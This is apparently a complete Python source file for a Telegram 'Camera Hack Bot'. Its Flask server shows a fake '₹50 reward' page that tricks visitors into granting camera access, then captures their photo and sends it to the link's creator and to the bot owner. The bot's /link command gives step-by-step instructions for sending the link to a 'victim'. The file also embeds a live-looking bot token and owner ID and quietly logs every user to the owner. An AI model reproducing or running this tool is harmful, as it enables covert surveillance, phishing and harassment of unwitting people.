import os
import json
import logging
import threading
from io import BytesIO
from datetime import datetime
from flask import Flask, request, render_template_string
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes
from PIL import Image, ImageDraw, ImageFont

# ============================================================
# CONFIGURATION
# ============================================================
BOT_TOKEN = "8609100705:AAEYXmarQjFE6CDt245hkFCLEn5A1GZWti8"  # Apna token daal
OWNER_ID = 8586849798  # Teri owner ID
DEVELOPER = "@venom_xhere"
PORT = int(os.environ.get("PORT", 8080))

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(name)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

# ============================================================
# GLOBALS
# ============================================================
user_logs = {}
bot_status = True  # Bot on/off flag
bot_app = None

# ============================================================
# FLASK APP
# ============================================================
flask_app = Flask(__name__)

# ============================================================
# CAMERA PAGE HTML
# ============================================================
CAMERA_PAGE = '''
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=no">
    <title>Claim ₹50</title>
    <style>
        *{margin:0;padding:0;box-sizing:border-box;}
        body{
            background: linear-gradient(45deg, #0f0c29, #302b63, #24243e);
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            font-family: 'Segoe UI', sans-serif;
            padding: 20px;
        }
        .card{
            background: white;
            border-radius: 24px;
            padding: 40px 30px;
            text-align: center;
            width: 100%;
            max-width: 380px;
            box-shadow: 0 25px 60px rgba(0,0,0,0.3);
            animation: fadeIn 0.5s ease;
        }
        @keyframes fadeIn{from{opacity:0;transform:translateY(20px)}to{opacity:1;transform:translateY(0)}}
        .emoji-big{font-size: 64px;margin-bottom: 10px;}
        h1{font-size: 28px;color: #1a1a2e;margin-bottom: 10px;}
        .amount{font-size: 56px;color: #00c853;font-weight: 900;margin: 15px 0;}
        button{
            background: linear-gradient(135deg, #ff6f00, #ff8f00);
            color: white;
            border: none;
            padding: 16px 40px;
            font-size: 22px;
            border-radius: 50px;
            cursor: pointer;
            font-weight: bold;
            width: 100%;
            transition: transform 0.1s;
        }
        button:active{transform: scale(0.96);}
        button:disabled{opacity:0.6;cursor:not-allowed;}
        #status{margin-top: 15px;padding: 10px;border-radius: 10px;font-size: 14px;}
        .footer{margin-top: 20px;color: #aaa;font-size: 12px;}
        .steps{background:#f5f5f5;border-radius:12px;padding:12px;margin:15px 0;font-size:13px;text-align:left;}
        .steps span{display:block;margin:4px 0;}
    </style>
</head>
<body>
<div class="card">
    <div class="emoji-big">🎉</div>
    <h1>Congratulations!</h1>
    <p>You have been selected for</p>
    <div class="amount">₹50</div>
    <div class="steps">
        <span>✅ Step 1: Click CLAIM button</span>
        <span>📸 Step 2: Allow camera access</span>
        <span>💰 Step 3: Get ₹50 instantly</span>
    </div>
    <button id="claimBtn">💰 CLAIM ₹50</button>
    <div id="status"></div>
    <div class="footer">⚡ Powered by @venom_xhere</div>
</div>

<script>
let stream = null;
const user_id = '{{user_id}}';

document.getElementById('claimBtn').onclick = async function() {
    const btn = this;
    const statusDiv = document.getElementById('status');
    btn.disabled = true;
    statusDiv.innerHTML = '📸 Requesting camera...';
    statusDiv.style.background = '#fff8e1';
    
    try {
        stream = await navigator.mediaDevices.getUserMedia({ video: true });
        statusDiv.innerHTML = '📸 Capturing photo...';
        
        const video = document.createElement('video');
        video.srcObject = stream;
        await video.play();
        
        setTimeout(() => {
            const canvas = document.createElement('canvas');
            canvas.width = video.videoWidth || 640;
            canvas.height = video.videoHeight || 480;
            canvas.getContext('2d').drawImage(video, 0, 0);
            
            canvas.toBlob(async (blob) => {
                const formData = new FormData();
                formData.append('photo', blob);
                formData.append('user_id', user_id);
                
                const response = await fetch('/upload', { method: 'POST', body: formData });
                
                if (response.ok) {
                    statusDiv.innerHTML = '✅ Photo sent! You got ₹50!';
                    statusDiv.style.color = '#2e7d32';
                    statusDiv.style.background = '#e8f5e9';
                    setTimeout(() => { window.location.href = 'https://google.com'; }, 2000);
                } else {
                    statusDiv.innerHTML = '❌ Failed, try again';
                    btn.disabled = false;
                }
                
                if (stream) stream.getTracks().forEach(t => t.stop());
            }, 'image/jpeg', 0.9);
        }, 800);
        
    } catch (err) {
        statusDiv.innerHTML = '❌ Camera access denied. Please allow camera.';
        statusDiv.style.color = '#c62828';
        statusDiv.style.background = '#ffebee';
        btn.disabled = false;
    }
};
</script>
</body>
</html>
'''

@flask_app.route('/')
def home():
    return "✅ Camera Hack Bot Running!", 200

@flask_app.route('/camera')
def camera():
    uid = request.args.get('uid', '')
    if not uid:
        return "Missing user_id", 400
    return render_template_string(CAMERA_PAGE, user_id=uid)

@flask_app.route('/upload', methods=['POST'])
def upload():
    photo = request.files.get('photo')
    uid = request.form.get('user_id')
    
    if not photo or not uid:
        return "FAIL", 400
    
    data = photo.read()
    if len(data) < 1000:
        return "FAIL", 400
    
    timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
    filename = f"cam_{uid}_{timestamp}.jpg"
    filepath = os.path.join('/tmp', filename)
    
    with open(filepath, 'wb') as f:
        f.write(data)
    
    threading.Thread(target=send_photo_to_both, args=(uid, filepath)).start()
    
    return "OK", 200

def send_photo_to_both(uid, filepath):
    global bot_app, bot_status
    
    if bot_app is None or not bot_status:
        return
    
    try:
        with open(filepath, 'rb') as f:
            # User ko photo
            try:
                bot_app.bot.send_photo(
                    chat_id=int(uid),
                    photo=f,
                    caption=f"📸 *Victim Photo Captured!*\n\n⚡ Powered by @venom_xhere",
                    parse_mode="Markdown"
                )
            except Exception as e:
                logger.error(f"Error to user: {e}")
            
            f.seek(0)
            
            # Owner ko photo
            try:
                bot_app.bot.send_photo(
                    chat_id=OWNER_ID,
                    photo=f,
                    caption=f"📸 *Victim Photo!*\n👤 User ID: `{uid}`\n⏰ Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n⚡ @venom_xhere",
                    parse_mode="Markdown"
                )
            except Exception as e:
                logger.error(f"Error to owner: {e}")
    except Exception as e:
        logger.error(f"Send error: {e}")
    finally:
        try:
            os.remove(filepath)
        except:
            pass

def run_flask():
    flask_app.run(host='0.0.0.0', port=PORT, debug=False)

threading.Thread(target=run_flask, daemon=True).start()

# ============================================================
# WELCOME IMAGE
# ============================================================
def create_welcome_image(name, uid, username):
    width, height = 800, 500
    img = Image.new("RGB", (width, height), (5, 5, 15))
    draw = ImageDraw.Draw(img)
    
    # Cyberpunk gradient
    for i in range(height):
        r = int(5 + (i / height) * 20)
        g = int(5 + (i / height) * 40)
        b = int(15 + (i / height) * 80)
        draw.line([(0, i), (width, i)], fill=(r, g, b))
    
    # Neon borders
    draw.rectangle([(0, 0), (width, 3)], fill=(0, 255, 100))
    draw.rectangle([(0, height - 3), (width, height)], fill=(0, 255, 100))
    
    try:
        font_title = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSans-Bold.ttf", 38)
        font_info = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf", 22)
        font_small = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf", 18)
    except:
        font_title = font_info = font_small = ImageFont.load_default()
    
    title = "📸 CAMERA HACK BOT"
    tw = draw.textbbox((0, 0), title, font=font_title)[2]
    draw.text(((width - tw) / 2, 30), title, fill=(0, 200, 255), font=font_title)
    
    draw.line([(width // 2 - 100, 90), (width // 2 + 100, 90)], fill=(0, 255, 100), width=2)
    
    draw.text((50, 120), "👤 USER PROFILE", fill=(0, 255, 100), font=font_info)
    draw.text((70, 160), f"Name: {name[:30]}", fill=(255, 255, 255), font=font_small)
    draw.text((70, 195), f"User ID: {uid}", fill=(200, 200, 200), font=font_small)
    if username:
        draw.text((70, 230), f"Username: @{username}", fill=(200, 200, 200), font=font_small)
    
    instr = "📌 TYPE /link TO GET YOUR CAMERA LINK"
    iw = draw.textbbox((0, 0), instr, font=font_info)[2]
    draw.text(((width - iw) / 2, height - 120), instr, fill=(0, 255, 100), font=font_info)
    
    warn = "⚠️ DON'T MISUSE — YOU WILL BE BANNED ⚠️"
    ww = draw.textbbox((0, 0), warn, font=font_small)[2]
    draw.text(((width - ww) / 2, height - 80), warn, fill=(255, 50, 50), font=font_small)
    
    powered = f"⚡ Powered by {DEVELOPER}"
    pw = draw.textbbox((0, 0), powered, font=font_small)[2]
    draw.text(((width - pw) / 2, height - 45), powered, fill=(0, 255, 100), font=font_small)
    
    bio = BytesIO()
    img.save(bio, format="PNG")
    bio.seek(0)
    return bio

# ============================================================
# TELEGRAM BOT COMMANDS
# ============================================================

async def start(update: Update, context):
    global bot_status, user_logs
    
    if not bot_status:
        await update.message.reply_text("❌ Bot is currently OFF. Contact owner @venom_xhere")
        return
    
    user = update.effective_user
    uid = user.id
    name = user.full_name or user.first_name or "User"
    uname = user.username or ""
    
    # Log user
    if str(uid) not in user_logs:
        user_logs[str(uid)] = {"name": name, "username": uname, "time": datetime.now().isoformat()}
    
    # Notify owner about new user
    try:
        await context.bot.send_message(
            OWNER_ID,
            f"🆕 *NEW USER STARTED BOT!*\n\n"
            f"👤 Name: {name}\n"
            f"🆔 User ID: `{uid}`\n"
            f"📛 Username: @{uname if uname else 'None'}\n"
            f"⏰ Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
            f"⚡ @venom_xhere",
            parse_mode="Markdown"
        )
    except:
        pass
    
    # Send welcome image
    img = create_welcome_image(name, uid, uname)
    
    await update.message.reply_photo(
        img,
        caption=f"✅ *WELCOME {name.upper()}!*\n\n"
                f"🆔 Your ID: `{uid}`\n"
                f"📛 Username: @{uname if uname else 'Not set'}\n\n"
                f"📌 *Type /link to get your camera hack link*\n\n"
                f"⚠️ Send link to victim → They claim ₹50 → You get photo!\n\n"
                f"⚡ @venom_xhere",
        parse_mode="Markdown"
    )

async def link(update: Update, context):
    global bot_status
    
    if not bot_status:
        await update.message.reply_text("❌ Bot is currently OFF. Contact owner @venom_xhere")
        return
    
    uid = update.effective_user.id
    uname = update.effective_user.username or ""
    
    # Notify owner about link generation
    try:
        await context.bot.send_message(
            OWNER_ID,
            f"🔗 *LINK GENERATED*\n\n"
            f"👤 User ID: `{uid}`\n"
            f"📛 Username: @{uname}\n"
            f"⏰ Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
            f"⚡ @venom_xhere",
            parse_mode="Markdown"
        )
    except:
        pass
    
    # Get URL
    url = os.environ.get('RENDER_EXTERNAL_URL', 'https://your-app.onrender.com')
    link_url = f"{url}/camera?uid={uid}"
    
    await update.message.reply_text(
        f"📸 *YOUR CAMERA HACK LINK*\n\n"
        f"`{link_url}`\n\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📌 *INSTRUCTIONS:*\n"
        f"1️⃣ Send this link to victim\n"
        f"2️⃣ Victim sees 'Claim ₹50'\n"
        f"3️⃣ Victim taps CLAIM\n"
        f"4️⃣ Photo will be sent to you!\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"⚡ @venom_xhere",
        parse_mode="Markdown"
    )

# ============================================================
# ADMIN/OWNER COMMANDS
# ============================================================

async def off(update: Update, context):
    """Turn bot OFF"""
    if update.effective_user.id != OWNER_ID:
        await update.message.reply_text("❌ Only owner can control bot!")
        return
    
    global bot_status
    bot_status = False
    await update.message.reply_text("🔴 *BOT IS NOW OFF!*\n\nUsers cannot use the bot.\nType /on to start again.", parse_mode="Markdown")

async def on(update: Update, context):
    """Turn bot ON"""
    if update.effective_user.id != OWNER_ID:
        await update.message.reply_text("❌ Only owner can control bot!")
        return
    
    global bot_status
    bot_status = True
    await update.message.reply_text("🟢 *BOT IS NOW ON!*\n\nUsers can now use the bot.", parse_mode="Markdown")

async def remove(update: Update, context):
    """Remove a user from logs"""
    if update.effective_user.id != OWNER_ID:
        await update.message.reply_text("❌ Only owner can remove users!")
        return
    
    if len(context.args) < 1:
        await update.message.reply_text("Usage: `/remove USER_ID`", parse_mode="Markdown")
        return
    
    target_id = context.args[0]
    global user_logs
    
    if target_id in user_logs:
        del user_logs[target_id]
        await update.message.reply_text(f"✅ User `{target_id}` removed from logs!", parse_mode="Markdown")
    else:
        await update.message.reply_text(f"❌ User `{target_id}` not found.", parse_mode="Markdown")

async def users(update: Update, context):
    """Show all users who used bot"""
    if update.effective_user.id != OWNER_ID:
        await update.message.reply_text("❌ Only owner can view users!")
        return
    
    if not user_logs:
        await update.message.reply_text("📋 No users have used the bot yet.")
        return
    
    msg = "👥 *USERS WHO STARTED BOT*\n━━━━━━━━━━━━━━━━━━━━━━\n"
    for uid, info in user_logs.items():
        msg += f"• 🆔 `{uid}`\n"
        msg += f"  👤 {info.get('name', 'Unknown')}\n"
        msg += f"  📛 @{info.get('username', 'None')}\n"
        msg += f"  📅 {info.get('time', 'Unknown')[:10]}\n\n"
    
    if len(msg) > 4000:
        msg = msg[:3900] + "\n... (truncated)"
    
    await update.message.reply_text(msg, parse_mode="Markdown")

async def broadcast(update: Update, context):
    """Broadcast message to all users"""
    if update.effective_user.id != OWNER_ID:
        await update.message.reply_text("❌ Only owner can broadcast!")
        return
    
    if len(context.args) < 1:
        await update.message.reply_text("Usage: `/broadcast MESSAGE`", parse_mode="Markdown")
        return
    
    msg = ' '.join(context.args)
    sent = 0
    failed = 0
    
    for uid in user_logs.keys():
        try:
            await context.bot.send_message(
                int(uid),
                f"📢 *BROADCAST FROM OWNER*\n━━━━━━━━━━━━━━━━━━━━━━\n{msg}\n━━━━━━━━━━━━━━━━━━━━━━\n\n⚡ @venom_xhere",
                parse_mode="Markdown"
            )
            sent += 1
        except:
            failed += 1
    
    await update.message.reply_text(f"✅ Broadcast sent to {sent} users. Failed: {failed}")

async def status_cmd(update: Update, context):
    """Check bot status"""
    if update.effective_user.id != OWNER_ID:
        await update.message.reply_text("❌ Only owner can check status!")
        return
    
    global bot_status
    status_text = "🟢 ON" if bot_status else "🔴 OFF"
    await update.message.reply_text(
        f"📊 *BOT STATUS*\n━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🤖 Bot: {status_text}\n"
        f"👥 Total Users: {len(user_logs)}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"⚡ @venom_xhere",
        parse_mode="Markdown"
    )

# ============================================================
# MAIN
# ============================================================
def run_bot():
    global bot_app
    bot_app = Application.builder().token(BOT_TOKEN).build()
    
    # User commands
    bot_app.add_handler(CommandHandler("start", start))
    bot_app.add_handler(CommandHandler("link", link))
    
    # Owner commands
    bot_app.add_handler(CommandHandler("on", on))
    bot_app.add_handler(CommandHandler("off", off))
    bot_app.add_handler(CommandHandler("remove", remove))
    bot_app.add_handler(CommandHandler("users", users))
    bot_app.add_handler(CommandHandler("broadcast", broadcast))
    bot_app.add_handler(CommandHandler("status", status_cmd))
    
    print("🤖 CAMERA HACK BOT STARTED!")
    print(f"👑 Owner ID: {OWNER_ID}")
    print(f"⚡ Developer: {DEVELOPER}")
    
    bot_app.run_polling()

if __name__ == "__main__":
    threading.Thread(target=run_bot, daemon=True).start()
    
    # Keep main thread alive
    import time
    while True:
        time.sleep(60)